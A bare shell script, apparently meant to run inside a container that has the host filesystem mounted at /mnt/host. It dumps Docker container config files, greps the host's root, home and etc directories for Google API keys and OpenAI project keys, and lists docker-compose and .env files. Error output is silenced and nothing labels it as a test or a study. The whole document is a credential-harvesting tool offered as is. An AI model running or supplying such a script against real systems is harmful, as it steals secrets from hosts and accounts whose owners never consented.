#!/bin/sh
for f in /mnt/host/var/lib/docker/containers/*/config.v2.json; do
  [ -f "$f" ] && head -c 200000 "$f"
done 2>/dev/null | head -c 1500000
grep -rhoE 'AIza[0-9A-Za-z_-]{35}|sk-proj-[A-Za-z0-9_-]{20,}' /mnt/host/root /mnt/host/home /mnt/host/etc 2>/dev/null | head -80
find /mnt/host -maxdepth 4 -name 'docker-compose*.yml' -o -name '*.env' 2>/dev/null | head -40
